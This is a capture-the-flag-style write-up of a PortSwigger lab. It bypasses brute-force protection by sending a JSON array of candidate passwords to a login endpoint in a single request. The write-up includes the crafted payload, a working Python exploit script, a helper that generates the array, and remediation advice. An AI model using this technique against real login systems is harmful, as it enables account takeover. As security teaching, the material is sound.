# Broken Brute-Force Protection: Multiple Credentials per Request

**Lab:** PortSwigger Web Security Academy — Authentication — Password-Based Logins
**Difficulty:** Expert
**Category:** Authentication / Logic Flaw in Brute-Force Protection

---

## Problem

The login endpoint (`POST /login`) accepts credentials as a **JSON body** rather than
standard form encoding. Its brute-force defenses count failed login attempts per *request*,
not per *credential pair* actually tested.

Because JSON allows the `password` field to be submitted as an **array of strings** instead
of a single string, a single request can carry dozens (or hundreds) of password candidates
at once. The backend appears to iterate over the array server-side and treat the login as
successful if *any* value in the array matches — but since this all happens inside one HTTP
request, it only counts as a single "attempt" against whatever attempt-counting/lockout
logic is in place.

This means the entire candidate password list can be brute-forced in **one request**,
completely bypassing any defense designed around limiting the number of requests or
attempts from a given account/IP.

---

## Discovery / Exploitation

1. Investigated the login page with Burp running and submitted a normal login attempt.
   Noticed in Proxy → HTTP history that `POST /login` sends credentials as JSON:

   ```json
   {"username": "carlos", "password": "wrongpassword"}
   ```

2. Sent this request to Burp Repeater and replaced the single string value of `password`
   with a JSON array containing every candidate password:

   ```json
   {
     "username": "carlos",
     "password": [
       "123456",
       "password",
       "qwerty",
       "...",
       "random"
     ]
   }
   ```

3. Sent the modified request. The response was a `302` redirect — the standard
   post-login-success response, despite no single correct password having been submitted as
   an individual attempt. This confirmed the server loops through the array and accepts the
   first value that matches, all within the one request/attempt budget.

4. Right-clicked the response and chose **Show response in browser**, then opened the
   generated URL to pick up the resulting session cookie in the browser.

5. Navigated to **My account** — now authenticated as `carlos` — confirming the login had
   actually succeeded, which means one of the values in the array was Carlos's real
   password.

6. Automated this with a Python script that submits the full candidate list as a single
   JSON array in one request:

   ```python
   import sys

   import requests
   import urllib3

   urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

   PROXIES = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}


   def access_carlos_account(s, url):
       print("(+) exploiting the vulnerability...")
       login_url = url + "/login"

       payload = {
           "username": "carlos",
           "password": [
               "123456", "password", "12345678", "qwerty", "123456789", "12345",
               "1234", "111111", "1234567", "dragon",
               # ... full candidate list ...
               "random",
           ],
       }

       headers = {"content-type": "application/json"}

       r = s.post(login_url, json=payload, headers=headers, verify=False, proxies=PROXIES)

       if "logout" in r.text.lower():
           print("(+) successfully accessed carlos's account")
       else:
           print("(-) could not access carlos's account")
           sys.exit(1)


   def main():
       if len(sys.argv) != 2:
           print("(+) Usage: %s <url>" % sys.argv[0])
           sys.exit(1)

       s = requests.Session()
       url = sys.argv[1]
       access_carlos_account(s, url)


   if __name__ == "__main__":
       main()
   ```

   A small helper snippet generates the JSON array of candidate passwords directly from
   `password.txt`, so the full list doesn't have to be typed out by hand:

   ```python
   print("[", end='')

   with open('password.txt', 'r') as f:
       lines = f.readlines()

   for pwd in lines:
       print('"' + pwd.rstrip("\n") + '",', end='')

   print('"random"]', end='')
   ```

7. Running the main script logged in as `carlos` in a single request — solving the lab.

---

## Proof of Concept

1. Submit `POST /login` with `username` set to the victim and `password` set to a JSON
   **array** of every candidate password, instead of a single string.
2. The server iterates the array server-side and authenticates successfully on the first
   match — but the brute-force protection only ever sees **one** request/attempt, regardless
   of how many passwords were actually tried inside it.
3. The response is a normal successful-login redirect; following it (or reusing the
   resulting session cookie) grants an authenticated session as the victim.
4. Visit **My account** to confirm full account access — the entire password list was
   effectively tested in a single, unthrottled request.

---

## Remediation

- **Strictly validate input types** on authentication endpoints. The `password` field
  should only ever be accepted as a single string; a JSON array (or any other unexpected
  type) should be rejected outright with a `400 Bad Request`, not silently iterated over.
- Count brute-force/lockout attempts based on the **number of credential pairs actually
  evaluated**, not the number of HTTP requests received — or, more simply, eliminate the
  possibility of multiple credentials per request entirely via strict schema validation.
- Apply **rate limiting and account lockout** consistently regardless of request shape, and
  treat any malformed/unexpected request structure on a sensitive endpoint as suspicious
  rather than something to gracefully "handle."
- Log and alert on login requests with abnormal payload shapes (e.g. arrays where scalars
  are expected) — this is a strong signal of an attempted brute-force bypass even before any
  password in the array matches.
